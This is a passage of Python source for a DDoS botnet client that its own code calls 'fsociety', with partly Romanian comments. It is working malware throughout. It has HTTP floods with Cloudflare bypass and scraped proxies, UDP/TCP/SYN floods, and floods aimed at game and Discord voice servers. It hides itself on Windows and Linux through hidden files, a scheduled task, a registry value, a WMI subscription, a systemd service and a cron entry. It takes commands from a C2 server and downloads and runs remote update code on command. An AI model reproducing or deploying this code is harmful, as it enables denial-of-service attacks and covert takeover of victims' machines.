            s = socks.socksocket()
            s.set_proxy(socks.SOCKS5, str(proxy[0]), int(proxy[1]))
            s.connect((str(urlparse(url).netloc), int(443)))
            ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
            s = ctx.wrap_socket(s, server_hostname=urlparse(url).netloc)
            try:
                for i in range(5000000000):
                    s.send(str.encode(req))
                    s.send(str.encode(req))
                    s.send(str.encode(req))
            except:
                s.close()
        except:
            s.close()
def remove_by_value(arr, val):
    return [item for item in arr if item != val]
def run(target, proxies, cfbp):
    if cfbp == 0 and len(proxies) > 0:
        proxy = random.choice(proxies)
        proxiedRequest = requests.Session()
        proxiedRequest.proxies = {'http': 'http://' + proxy}
        headers = {'User-Agent': rand_ua()}
        try:
            response = proxiedRequest.get(target, headers=headers)
            if 200 <= response.status_code <= 226:
                for _ in range(100):
                    proxiedRequest.get(target, headers=headers)
            else:
                proxies = remove_by_value(proxies, proxy)
        except requests.RequestException as e:
            proxies = remove_by_value(proxies, proxy)
    elif cfbp == 1 and len(proxies) > 0:
        headers = {'User-Agent': rand_ua()}
        scraper = cloudscraper.create_scraper()
        proxy = random.choice(proxies)
        proxies = {'http': 'http://' + proxy}
        try:
            a = scraper.get(target, headers=headers, proxies=proxies, timeout=15)
            if 200 <= a.status_code <= 226:
                for _ in range(100):
                    scraper.get(target, headers=headers, proxies=proxies, timeout=15)
            else:
                proxies = remove_by_value(proxies, proxy)
        except requests.RequestException as e:
            proxies = remove_by_value(proxies, proxy)
    else:
        headers = {'User-Agent': rand_ua()}
        scraper = cloudscraper.create_scraper()
        try:
            scraper.get(target, headers=headers, timeout=15)
        except:
            pass
def thread(target, proxies, cfbp):
    while True:
        run(target, proxies, cfbp)
        time.sleep(1)
def httpio(target, times, threads, attack_type):
    proxies = []
    if attack_type == 'PROXY' or attack_type == 'proxy':
        cfbp = 0
        try:
            proxyscrape_http = requests.get('https://api.proxyscrape.com/v2/?request=getproxies&protocol=http&timeout=10000&country=all&ssl=all&anonymity=all')
            proxy_list_http = requests.get('https://www.proxy-list.download/api/v1/get?type=http')
            raw_github_http = requests.get('https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt')
            proxies = proxyscrape_http.text.replace('\r', '').split('\n')
            proxies += proxy_list_http.text.replace('\r', '').split('\n')
            proxies += raw_github_http.text.replace('\r', '').split('\n')
        except:
            pass
    elif attack_type == 'NORMAL' or attack_type == 'normal':
        cfbp = 1
        try:
            proxyscrape_http = requests.get('https://api.proxyscrape.com/v2/?request=getproxies&protocol=http&timeout=10000&country=all&ssl=all&anonymity=all')
            proxy_list_http = requests.get('https://www.proxy-list.download/api/v1/get?type=http')
            raw_github_http = requests.get('https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt')
            proxies = proxyscrape_http.text.replace('\r', '').split('\n')
            proxies += proxy_list_http.text.replace('\r', '').split('\n')
            proxies += raw_github_http.text.replace('\r', '').split('\n')
        except:
            pass
    processes = []
    for _ in range(threads):
        p = Process(target=thread, args=(target, proxies, cfbp))
        processes.append(p)
        p.start()
    time.sleep(times)
    for p in processes:
        os.kill(p.pid, 9)
def CFB(url, port, secs):
    url = url + ":" + port
    while time.time() < secs:
        random_list = random.choice(("FakeUser", "User"))
        headers = ""
        if "FakeUser" in random_list:
            headers = {'User-Agent': rand_ua()}
        else:
            headers = {'User-Agent': rand_ua()}
        scraper = cloudscraper.create_scraper()
        scraper = cloudscraper.CloudScraper()
        for _ in range(1500):
            scraper.get(url, headers=headers, timeout=15)
            scraper.head(url, headers=headers, timeout=15)
def STORM_attack(ip, port, secs):
    ip = ip + ":" + port
    end_time = time.time() + int(secs)
    
    # Create multiple sessions and scrapers
    sessions = [requests.Session() for _ in range(5)]
    scrapers = [cloudscraper.create_scraper() for _ in range(5)]
    
    while time.time() < end_time:
        try:
            # Enhanced headers with varying fields
            headers = {
                'User-Agent': rand_ua(),
                'Accept': '*/*',
                'Accept-Language': 'en-US,en;q=0.5',
                'Accept-Encoding': 'gzip, deflate',
                'X-Forwarded-For': f'{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}',
                'X-Requested-With': 'XMLHttpRequest',
                'Connection': 'keep-alive',
                'Cache-Control': 'max-age=0',
                'DNT': '1',
                'Sec-Fetch-Dest': random.choice(['document', 'empty', 'object']),
                'Sec-Fetch-Mode': random.choice(['navigate', 'cors', 'no-cors']),
                'Sec-Fetch-Site': random.choice(['none', 'same-origin', 'cross-site'])
            }
            
            # Parallel attacks using all sessions and scrapers
            for session in sessions:
                try:
                    session.get(ip, headers=headers, timeout=1)
                    session.head(ip, headers=headers, timeout=1)
                    session.post(ip, headers=headers, data=random._urandom(random.randint(1024, 4096)), timeout=1)
                except:
                    continue
                    
            for scraper in scrapers:
                try:
                    scraper.get(ip, headers=headers, timeout=1)
                    scraper.head(ip, headers=headers, timeout=1)
                    scraper.post(ip, headers=headers, data=random._urandom(random.randint(1024, 4096)), timeout=1)
                except:
                    continue
        except:
            pass
def GET_attack(ip, port, secs):
    ip = ip + ":" + port
    scraper = cloudscraper.create_scraper()
    scraper = cloudscraper.CloudScraper()
    s = requests.Session()
    end_time = time.time() + int(secs)
    
    while time.time() < end_time:
        try:
            headers = {
                'User-Agent': rand_ua(),
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                'Accept-Language': 'en-US,en;q=0.5',
                'Accept-Encoding': 'gzip, deflate',
                'X-Forwarded-For': f'{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}',
                'Connection': 'keep-alive',
                'Pragma': 'no-cache',
                'Cache-Control': 'no-cache',
                'Upgrade-Insecure-Requests': '1'
            }
            
            # Multiple request types in parallel
            for _ in range(100):
                try:
                    # Regular GET request
                    requests.get(ip, headers=headers, timeout=1)
                    # CloudScraper request
                    scraper.get(ip, headers=headers, timeout=1)
                    # HEAD request
                    requests.head(ip, headers=headers, timeout=1)
                    # Session request
                    s.get(ip, headers=headers, timeout=1)
                except:
                    continue
        except:
            pass
def attack_udp(ip, port, secs, size):
    while time.time() < secs:
        try:
            # Use multiple sockets in parallel
            sockets = [socket.socket(socket.AF_INET, socket.SOCK_DGRAM) for _ in range(5)]
            for s in sockets:
                try:
                    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
                    dport = random.randint(1, 65535) if port == 0 else port
                    # Vary packet sizes and encrypt data
                    packet_size = random.randint(size//2, size) if size < 65500 else random.randint(32768, 65500)
                    base_data = random._urandom(packet_size)
                    encrypted_data = encryption_handler.encrypt_packet(base_data)
                    for _ in range(50):  # Send multiple encrypted packets per socket
                        s.sendto(encrypted_data, (ip, dport))
                except:
                    pass
            # Cleanup sockets
            for s in sockets:
                try:
                    s.close()
                except:
                    pass
        except:
            pass
def attack_tcp(ip, port, secs, size):
    while time.time() < secs:
        try:
            # Create multiple parallel connections
            sockets = []
            for _ in range(10):  # Maintain 10 concurrent connections
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
                    s.settimeout(5)
                    s.connect((ip, port))
                    sockets.append(s)
                except:
                    pass
            
            # Send data on all connections
            for s in sockets:
                try:
                    # Vary packet sizes and types
                    packet_size = random.randint(size//2, size) if size < 65500 else random.randint(32768, 65500)
                    data = random._urandom(packet_size)
                    # Add HTTP-like headers to bypass filters
                    fake_http = f"GET / HTTP/1.1\r\nHost: {ip}\r\nUser-Agent: {rand_ua()}\r\nConnection: keep-alive\r\n\r\n".encode()
                    s.send(fake_http + data)
                except:
                    pass
                    
            # Cleanup sockets
            for s in sockets:
                try:
                    s.close()
                except:
                    pass
        except:
            pass
def attack_SYN(ip, port, secs):
    while time.time() < secs:
        try:
            # Create multiple sockets for parallel SYN floods
            sockets = [socket.socket(socket.AF_INET, socket.SOCK_STREAM) for _ in range(10)]
            for s in sockets:
                try:
                    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
                    s.setblocking(0)  # Non-blocking mode
                    # Generate random source ports
                    source_port = random.randint(1024, 65535)
                    # TCP flags for SYN packet (more sophisticated)
                    flags = 0b01000010  # SYN + ECN
                    # Create TCP header with random sequence numbers
                    seq = random.randint(1000000000, 4000000000)
                    window = random.randint(8192, 65535)
                    pkt = struct.pack('!HHIIBBHHH',
                        source_port,   # Source port
                        port,          # Destination port
                        seq,           # Sequence number
                        0,             # Acknowledgement
                        5 << 4,        # Data offset
                        flags,         # Flags
                        window,        # Window size
                        0,             # Checksum
                        0              # Urgent pointer
                    )
                    # Send multiple SYN packets
                    for _ in range(50):
                        try:
                            s.sendto(pkt, (ip, port))
                        except:
                            pass
                except:
                    pass
            # Cleanup
            for s in sockets:
                try:
                    s.close()
                except:
                    pass
        except:
            pass
def attack_tup(ip, port, secs, size):
    while time.time() < secs:
        udp = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        tcp = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        dport = random.randint(1, 65535) if port == 0 else port
        try:
            data = random._urandom(size)
            tcp.connect((ip, port))
            udp.sendto(data, (ip, dport))
            tcp.send(data)
        except:
            pass
def attack_hex(ip, port, secs):
    payload = b'\x55\x55\x55\x55\x00\x00\x00\x01'
    while time.time() < secs:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        for _ in range(6):
            s.sendto(payload, (ip, port))
def attack_vse(ip, port, secs):
    payload = b'\xff\xff\xff\xff\x54\x53\x6f\x75\x72\x63\x65\x20\x45\x6e\x67\x69\x6e\x65\x20\x51\x75\x65\x72\x79\x00'
    while time.time() < secs:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        for _ in range(2):
            s.sendto(payload, (ip, port))
def attack_roblox(ip, port, secs, size):
    end_time = secs if isinstance(secs, float) else time.time() + int(secs)
    while time.time() < end_time:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            dport = random.randint(1, 65535) if port == 0 else port
            payload = random._urandom(size)
            header = b'\x1bRobloxFlood' + random._urandom(4)
            for _ in range(2000):
                s.sendto(header + payload, (ip, dport))
            s.close()
        except:
            pass
def attack_junk(ip, port, secs):
    payload = b'\x00' * 70
    while time.time() < secs:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        for _ in range(3):
            s.sendto(payload, (ip, port))
def attack_minecraft(ip, port, secs):
    import struct
    end_time = time.time() + int(secs)
    while time.time() < end_time:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(2)
            s.connect((ip, int(port)))
            host = ip.encode('utf-8')
            packet = b''
            packet += b'\x00'
            packet += b'\x04'
            packet += struct.pack('B', len(host)) + host
            packet += struct.pack('>H', int(port))
            packet += b'\x01'
            length = len(packet)
            s.send(struct.pack('B', length) + packet)
            s.close()
        except:
            pass
def attack_fivem(cfx_url, secs):
    end_time = time.time() + int(secs)
    url = f'https://{cfx_url}' if not cfx_url.startswith('https://') else cfx_url
    while time.time() < end_time:
        try:
            requests.get(url, timeout=3)
        except:
            pass

def attack_amongus(ip, port, secs):
    """Among Us server attack using game packets and UDP flood"""
    # Among Us packet structures
    HANDSHAKE = bytes([
        0x08,  # Reliable packet
        0x00,  # Normal message
        0x01,  # Handshake
        0x00   # Client ID
    ])
    
    GAME_DATA = bytes([
        0x01,  # Game Data
        0x00,  # Room Code
        0x05,  # Join Game
        0x02,  # Player Data
    ]) + random._urandom(40)  # Random player data
    
    # Additional Among Us packet types
    LOBBY_DATA = bytes([
        0x02,  # Lobby Data
        0x01,  # Create Game
        0x00,  # Public Game
    ]) + random._urandom(32)
    
    PLAYER_MOVE = bytes([
        0x03,  # Movement Data
        0x01,  # Position Update
    ]) + random._urandom(16)
    
    EMERGENCY = bytes([
        0x04,  # Emergency Meeting
        0x01,  # Report Body
    ]) + random._urandom(8)
    
    end_time = time.time() + int(secs)
    while time.time() < end_time:
        try:
            # Game protocol attack
            s1 = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s2 = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            
            s1.connect((ip, int(port)))
            s2.connect((ip, int(port)))
            
            # Send game protocol packets
            for _ in range(25):
                s1.send(HANDSHAKE + random._urandom(8))
                s1.send(GAME_DATA)
                s1.send(LOBBY_DATA)
                s1.send(PLAYER_MOVE)
                s1.send(EMERGENCY)
            
            # UDP flood attack
            for _ in range(100):
                payload = random._urandom(random.randint(512, 2048))  # Random sized payload
                dport = random.randint(1, 65535) if port == 0 else int(port)  # Random port if port=0
                s2.sendto(payload, (ip, dport))
            
            s1.close()
            s2.close()
        except:
            pass
        
        try:
            # Additional UDP flood
            s3 = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            for _ in range(50):
                dport = random.randint(1, 65535) if port == 0 else int(port)
                data = random._urandom(random.randint(1024, 65500))  # Large random payload
                s3.sendto(data, (ip, dport))
            s3.close()
        except:
            pass
def attack_dns(ip, port, secs):
    dns_query = (
        b'\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00'
        b'\x03www\x06google\x03com\x00\x00\x01\x00\x01'
    )
    end_time = time.time() + int(secs)
    while time.time() < end_time:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.sendto(dns_query, (ip, int(port)))
            s.close()
        except:
            pass

def attack_discord(ip, port, secs):
    """Discord voice server attack using UDP flood with specific packet structure"""
    # Discord voice packet structure (RTP-like format)
    header = bytes([
        0x80, 0x78, 0x00, 0x01,  # RTP header
        0x00, 0x00, 0x00, 0x00,  # Timestamp
        0x00, 0x00, 0x00, 0x00   # SSRC
    ])
    payload = random._urandom(1024)  # Random voice data
    packet = header + payload
    
    end_time = time.time() + int(secs)
    while time.time() < end_time:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect((ip, int(port)))
            for _ in range(500):  # Send multiple packets per connection
                s.send(packet)
            s.close()
        except:
            pass
# Stealth and Persistence
def ensure_stealth_persistence():
    try:
        username = getpass.getuser()
        script_path = os.path.abspath(__file__)
        
        if IS_WINDOWS:
            # Windows stealth persistence
            # Hide in Windows directory using system-like name
            sys_dir = os.path.join(os.environ.get("SYSTEMROOT", "C:\\Windows"), "System32", "drivers", "etc", "services")
            if not os.path.exists(sys_dir):
                os.makedirs(sys_dir, exist_ok=True)
            
            target_name = f"winsvc{random.randint(1000, 9999)}.dat"  # Use .dat extension to look like system file
            target_path = os.path.join(sys_dir, target_name)
            
            if os.path.abspath(script_path) != os.path.abspath(target_path):
                # Copy file with system attributes
                shutil.copyfile(script_path, target_path)
                try:
                    # Set system and hidden attributes
                    ctypes.windll.kernel32.SetFileAttributesW(target_path, 0x4 | 0x2)  # SYSTEM | HIDDEN
                except:
                    pass
            
            try:
                pythonw = sys.executable.replace('python.exe', 'pythonw.exe')
                
                # Use WMI to create a hidden task (more stealthy than schtasks)
                vbs_script = f'''
                Set service = CreateObject("Schedule.Service")
                service.Connect
                Set rootFolder = service.GetFolder("\\")
                Set taskDefinition = service.NewTask(0)
                Set principal = taskDefinition.Principal
                principal.RunLevel = 1
                Set triggers = taskDefinition.Triggers
                Set trigger = triggers.Create(9)
                trigger.Id = "SystemServiceTrigger"
                trigger.Enabled = True
                Set Action = taskDefinition.Actions.Create(0)
                Action.Path = "{pythonw}"
                Action.Arguments = "{target_path}"
                taskDefinition.Settings.Hidden = True
                taskDefinition.Settings.StartWhenAvailable = True
                taskDefinition.Settings.DisallowStartIfOnBatteries = False
                taskDefinition.Settings.StopIfGoingOnBatteries = False
                rootFolder.RegisterTaskDefinition "WindowsSystemService", taskDefinition, 6, , , 3
                '''
                
                # Execute VBS script silently
                vbs_path = os.path.join(os.environ.get("TEMP"), f"sys{random.randint(1000,9999)}.vbs")
                with open(vbs_path, 'w') as f:
                    f.write(vbs_script)
                subprocess.run(['cscript', '//nologo', vbs_path], creationflags=subprocess.CREATE_NO_WINDOW, capture_output=True)
                os.remove(vbs_path)
                
                # Registry persistence (using a system-like key name)
                key_path = r"Software\Microsoft\Windows\CurrentVersion\Explorer\Shell Folders"
                try:
                    reg_key = winreg.CreateKeyEx(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_WRITE)
                    winreg.SetValueEx(reg_key, "SystemCache", 0, winreg.REG_SZ, f'"{pythonw}" "{target_path}"')
                    winreg.CloseKey(reg_key)
                except:
                    pass
                
                # Additional stealth WMI persistence
                try:
                    wmi_script = f'''
                    $Filter = Set-WmiInstance -Namespace root/subscription -Class __EventFilter -Arguments @{{
                        EventNamespace = 'root/cimv2'
                        Name = 'SystemMaintenanceFilter'
                        Query = "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'"
                        QueryLanguage = 'WQL'
                    }}
                    $Consumer = Set-WmiInstance -Namespace root/subscription -Class CommandLineEventConsumer -Arguments @{{
                        Name = 'SystemMaintenanceConsumer'
                        CommandLineTemplate = '{pythonw} {target_path}'
                    }}
                    Set-WmiInstance -Namespace root/subscription -Class __FilterToConsumerBinding -Arguments @{{
                        Filter = $Filter
                        Consumer = $Consumer
                    }}
                    '''
                    ps_path = os.path.join(os.environ.get("TEMP"), f"maintenance{random.randint(1000,9999)}.ps1")
                    with open(ps_path, 'w') as f:
                        f.write(wmi_script)
                    subprocess.run(['powershell', '-ExecutionPolicy', 'Bypass', '-WindowStyle', 'Hidden', '-File', ps_path], 
                                creationflags=subprocess.CREATE_NO_WINDOW, capture_output=True)
                    os.remove(ps_path)
                except:
                    pass
                
            except:
                pass
                
            # Relaunch if not already in target location
            if os.path.abspath(script_path) != os.path.abspath(target_path):
                try:
                    subprocess.Popen([pythonw, target_path], 
                                   creationflags=subprocess.CREATE_NO_WINDOW | subprocess.DETACHED_PROCESS,
                                   close_fds=True,
                                   start_new_session=True)
                except:
                    pass
                sys.exit(0)
                
        else:
            # Linux/Unix stealth persistence
            home = os.path.expanduser("~")
            target_dir = os.path.join(home, ".config", "systemd", "user")
            if not os.path.exists(target_dir):
                os.makedirs(target_dir, mode=0o700)
            
            target_path = os.path.join(target_dir, ".system-helper")  # Hidden file
            if os.path.abspath(script_path) != os.path.abspath(target_path):
                shutil.copyfile(script_path, target_path)
                os.chmod(target_path, 0o700)  # Only owner can access
                
                # Multiple persistence methods
                try:
                    # Systemd user service
                    service_content = f'''[Unit]
Description=System Helper Service
After=default.target

[Service]
Type=simple
ExecStart=/usr/bin/python3 {target_path}
Restart=always

[Install]
WantedBy=default.target
'''
                    service_path = os.path.join(target_dir, "helper.service")
                    with open(service_path, 'w') as f:
                        f.write(service_content)
                    
                    subprocess.run(['systemctl', '--user', 'enable', 'helper.service'])
                    subprocess.run(['systemctl', '--user', 'start', 'helper.service'])
                except:
                    pass
                
                # Stealth crontab entry
                try:
                    cron_cmd = f"@reboot sleep 60 && /usr/bin/python3 {target_path} >/dev/null 2>&1\n"
                    current_cron = subprocess.run(['crontab', '-l'], capture_output=True, text=True).stdout
                    if cron_cmd not in current_cron:
                        subprocess.run(['crontab', '-'], input=current_cron + cron_cmd, text=True)
                except:
                    pass
                
                # Start in background
                try:
                    subprocess.Popen(['python3', target_path],
                                   start_new_session=True,
                                   stdout=subprocess.DEVNULL,
                                   stderr=subprocess.DEVNULL)
                    sys.exit(0)
                except:
                    pass
    except:
        pass
# Watchdog to keep process alive (simplified without psutil)
def watchdog():
    script_path = os.path.abspath(__file__)
    pythonw = sys.executable.replace('python.exe', 'pythonw.exe')
    script_path = os.path.abspath(__file__)
    while True:
        try:
            time.sleep(5)
            if not os.path.exists(script_path):
                try:
                    subprocess.Popen([pythonw, script_path], creationflags=subprocess.CREATE_NO_WINDOW, close_fds=True)
                except Exception:
                    subprocess.Popen([sys.executable, script_path], creationflags=subprocess.CREATE_NO_WINDOW, close_fds=True)
        except Exception:
            pass
# Socket cleanup utility
def cleanup_socket(sock):
    try:
        sock.shutdown(socket.SHUT_RDWR)
    except:
        pass
    try:
        sock.close()
    except:
        pass

# C2 Connection with Persistent Reconnection
def connect_to_c2():
    """Establishes connection with the C2 server with exponential backoff"""
    retry_count = 0
    
    while True:
        c2 = None
        try:
            c2 = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            c2.setsockopt(socket.SOL_SOCKET, socket.SO_KEEPALIVE, 1)
            c2.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            c2.settimeout(SOCKET_TIMEOUT)
            c2.connect((FSOCIETYC2_ADDRESS, FSOCIETYC2_PORT))
            c2.settimeout(None)
            
            def recv_until(sock, keywords, timeout=15):
                sock.settimeout(timeout)
                data = ''
                try:
                    while True:
                        chunk = sock.recv(1024).decode(errors='ignore')
                        if not chunk:
                            break
                        data += chunk
                        for k in keywords:
                            if k in data:
                                return data
                except socket.timeout:
                    return data
                finally:
                    sock.settimeout(None)
                    
            # Handshake
            data = recv_until(c2, ['Captcha', 'Username', 'Password'], timeout=20)
            if 'Captcha' in data:
                c2.send('669787761736865726500'.encode())
                
            data = recv_until(c2, ['Username'], timeout=10)
            if 'Username' in data:
                c2.send(f'BOT_{BOT_ID}'.encode())
                
            data = recv_until(c2, ['Password'], timeout=10)
            if 'Password' in data:
                c2.send('\xff\xff\xff\xff\75'.encode('cp1252'))
                
            # Reset retry count on successful connection
            retry_count = 0
            return c2
            
        except Exception as e:
            # Clean up failed connection
            if c2:
                try:
                    c2.close()
                except:
                    pass
                    
            retry_count += 1
            
            # Check if we've exceeded max retries (0 means infinite)
            if MAX_RETRIES > 0 and retry_count >= MAX_RETRIES:
                print(f"Maximum connection retries ({MAX_RETRIES}) exceeded")
                sys.exit(1)
                
            # Calculate backoff time: min(5 minutes, base * 2^(retry-1))
            backoff = min(300, RECONNECT_INTERVAL * (2 ** (retry_count - 1)))
            print(f"Connection attempt {retry_count} failed. Retrying in {backoff} seconds...")
            time.sleep(backoff)
# Main Loop
def check_pending_update():
    try:
        update_file = os.path.join(os.environ['TEMP'], 'fsociety_pending_update.txt')
        if os.path.exists(update_file):
            with open(update_file, 'r') as f:
                update_url = f.read().strip()
            if update_url:
                try:
                    temp_path = os.path.join(os.environ['TEMP'], f'bot_update_{random.randint(1000,9999)}.py')
                    r = requests.get(update_url, timeout=30)
                    with open(temp_path, 'wb') as f:
                        f.write(r.content)
                    shutil.copyfile(temp_path, os.path.abspath(__file__))
                    os.remove(update_file)  # Șterge fișierul după update reușit
                    pythonw = sys.executable.replace('python.exe', 'pythonw.exe')
                    subprocess.Popen([pythonw, os.path.abspath(__file__)], creationflags=subprocess.CREATE_NO_WINDOW, close_fds=True)
                    sys.exit(0)
                except:
                    pass  # Dacă update-ul eșuează, va încerca din nou la următoarea pornire
    except:
        pass

def handle_connection_error(c2_socket):
    """Handle socket cleanup and reconnection delay"""
    if c2_socket:
        cleanup_socket(c2_socket)
    time.sleep(RECONNECT_INTERVAL)

def main():
    ensure_stealth_persistence()
    threading.Thread(target=watchdog, daemon=True).start()
    check_pending_update()  # Verifică dacă există update la pornire
    
    while True:
        c2 = None
        try:
            # Try to connect to C2
            c2 = connect_to_c2()
            if not c2:
                time.sleep(RECONNECT_INTERVAL)
                continue

            # Main communication loop
            while True:
                try:
                    c2.settimeout(SOCKET_TIMEOUT)
                    encrypted_data = c2.recv(1024)
                    if not encrypted_data:
                        raise Exception("Connection lost")
                    # Decrypt received data
                    data = encryption_handler.decrypt_packet(encrypted_data).decode().strip()
                    c2.settimeout(None)
                except Exception as e:
                    handle_connection_error(c2)
                    break  # Break inner loop to reconnect
                args = data.split(' ')
                command = args[0].upper()
                # Stop previous attack threads
                global current_attack_threads, stop_attack
                stop_attack.set()
                for t in current_attack_threads:
                    t.join(timeout=2)
                current_attack_threads = []
                stop_attack.clear()
                def attack_wrapper(func, *fargs):
                    def wrapped():
                        while not stop_attack.is_set():
                            func(*fargs)
                            break
                    return wrapped

                # UPDATE logic (doar root poate trimite comanda)
                if command == 'UPDATE' and len(args) == 2:
                    update_url = args[1]
                    try:
                        # Salvăm URL-ul de update pentru execuție la repornire dacă eșuează acum
                        with open(os.path.join(os.environ['TEMP'], 'fsociety_pending_update.txt'), 'w') as f:
                            f.write(update_url)
                        # Încercăm update imediat
                        temp_path = os.path.join(os.environ['TEMP'], f'bot_update_{random.randint(1000,9999)}.py')
                        r = requests.get(update_url, timeout=30)
                        with open(temp_path, 'wb') as f:
                            f.write(r.content)
                        shutil.copyfile(temp_path, os.path.abspath(__file__))
                        os.remove(os.path.join(os.environ['TEMP'], 'fsociety_pending_update.txt'))  # Ștergem fișierul după succes
                        pythonw = sys.executable.replace('python.exe', 'pythonw.exe')
                        subprocess.Popen([pythonw, os.path.abspath(__file__)], creationflags=subprocess.CREATE_NO_WINDOW, close_fds=True)
                        sys.exit(0)
                    except Exception as e:
                        pass  # URL-ul rămâne salvat pentru încercare la următoarea pornire
                if command == '.DGB':
                    ip = args[1]
                    timer = args[2]
                    t = threading.Thread(target=attack_wrapper(dgb_attack, ip, timer), daemon=True)
                    current_attack_threads.append(t)
                    t.start()
                elif command == '.STRESS':
                    ip = args[1]
                    timer = args[2]
                    t = threading.Thread(target=attack_wrapper(stress_attack, ip, timer), daemon=True)
                    current_attack_threads.append(t)
                    t.start()
                elif command == '.CFBYPASSV2':
                    target = args[1]
                    duration = int(args[2])
                    threads = int(args[3]) if len(args) > 3 else 10
                    t = threading.Thread(target=attack_wrapper(cfbypassv2_attack, target, duration, threads), daemon=True)
                    current_attack_threads.append(t)
                    t.start()
                elif command == '.UDP':
                    ip = args[1]
                    port = int(args[2])
                    secs = time.time() + int(args[3])
                    size = int(args[4])
                    threads = int(args[5])
                    for _ in range(threads):
                        t = threading.Thread(target=attack_wrapper(attack_udp, ip, port, secs, size), daemon=True)
                        current_attack_threads.append(t)
                        t.start()
                elif command == '.TCP':
                    ip = args[1]
                    port = int(args[2])
                    secs = time.time() + int(args[3])
                    size = int(args[4])
                    threads = int(args[5])
                    for _ in range(threads):
                        t = threading.Thread(target=attack_wrapper(attack_tcp, ip, port, secs, size), daemon=True)
                        current_attack_threads.append(t)
                        t.start()
                elif command == '.NTP':
                    ip = args[1]
                    port = int(args[2])
                    timer = time.time() + int(args[3])
                    threads = int(args[4])
                    for _ in range(threads):
                        t = threading.Thread(target=attack_wrapper(NTP, ip, port, timer), daemon=True)
                        current_attack_threads.append(t)
                        t.start()
                elif command == '.MEM':
                    ip = args[1]
                    port = int(args[2])
                    timer = time.time() + int(args[3])
                    threads = int(args[4])
                    for _ in range(threads):
                        t = threading.Thread(target=attack_wrapper(MEM, ip, port, timer), daemon=True)
                        current_attack_threads.append(t)
                        t.start()
                elif command == '.ICMP':
                    ip = args[1]
                    timer = time.time() + int(args[2])
                    threads = int(args[3])
                    for _ in range(threads):
                        t = threading.Thread(target=attack_wrapper(icmp, ip, timer), daemon=True)
                        current_attack_threads.append(t)
                        t.start()
                elif command == '.POD':
                    ip = args[1]
                    timer = time.time() + int(args[2])
                    threads = int(args[3])
                    for _ in range(threads):
                        t = threading.Thread(target=attack_wrapper(pod, ip, timer), daemon=True)
                        current_attack_threads.append(t)
                        t.start()
                elif command == '.TUP':
                    ip = args[1]
                    port = int(args[2])
                    secs = time.time() + int(args[3])
                    size = int(args[4])
                    threads = int(args[5])
                    for _ in range(threads):
                        t = threading.Thread(target=attack_wrapper(attack_tup, ip, port, secs, size), daemon=True)
                        current_attack_threads.append(t)
                        t.start()
                elif command == '.HEX':
                    ip = args[1]
                    port = int(args[2])
                    secs = time.time() + int(args[3])
                    threads = int(args[4])
                    for _ in range(threads):
                        t = threading.Thread(target=attack_wrapper(attack_hex, ip, port, secs), daemon=True)
                        current_attack_threads.append(t)
                        t.start()
                elif command == '.ROBLOX':
                    ip = args[1]
                    port = int(args[2])
                    secs = time.time() + int(args[3])
                    size = int(args[4])
                    threads = int(args[5])
                    for _ in range(threads):
                        t = threading.Thread(target=attack_wrapper(attack_roblox, ip, port, secs, size), daemon=True)
                        current_attack_threads.append(t)
                        t.start()
                elif command == '.VSE':
                    ip = args[1]
                    port = int(args[2])
                    secs = time.time() + int(args[3])
                    threads = int(args[4])
                    for _ in range(threads):
                        t = threading.Thread(target=attack_wrapper(attack_vse, ip, port, secs), daemon=True)
                        current_attack_threads.append(t)
                        t.start()
                elif command == '.JUNK':
                    ip = args[1]
                    port = int(args[2])
                    secs = time.time() + int(args[3])
                    size = int(args[4])
                    threads = int(args[5])
                    for _ in range(threads):
                        t1 = threading.Thread(target=attack_wrapper(attack_junk, ip, port, secs), daemon=True)
                        t2 = threading.Thread(target=attack_wrapper(attack_udp, ip, port, secs, size), daemon=True)
                        t3 = threading.Thread(target=attack_wrapper(attack_tcp, ip, port, secs, size), daemon=True)
                        current_attack_threads.extend([t1, t2, t3])
                        t1.start()
                        t2.start()
                        t3.start()
                elif command == '.SYN':
                    ip = args[1]
                    port = int(args[2])
                    secs = time.time() + int(args[3])
                    threads = int(args[4])
                    for _ in range(threads):
                        t = threading.Thread(target=attack_wrapper(attack_SYN, ip, port, secs), daemon=True)
                        current_attack_threads.append(t)
                        t.start()
                elif command == ".HTTPSTORM":
                    url = args[1]
                    port = args[2]
                    secs = time.time() + int(args[3])
                    threads = int(args[4])
                    for _ in range(threads):
                        t = threading.Thread(target=attack_wrapper(STORM_attack, url, port, secs), daemon=True)
                        current_attack_threads.append(t)
                        t.start()
                elif command == ".HTTPGET":
                    url = args[1]
                    port = args[2]
                    secs = time.time() + int(args[3])
                    threads = int(args[4])
                    for _ in range(threads):
                        t = threading.Thread(target=attack_wrapper(GET_attack, url, port, secs), daemon=True)
                        current_attack_threads.append(t)
                        t.start()
                elif command == ".HTTPCFB":
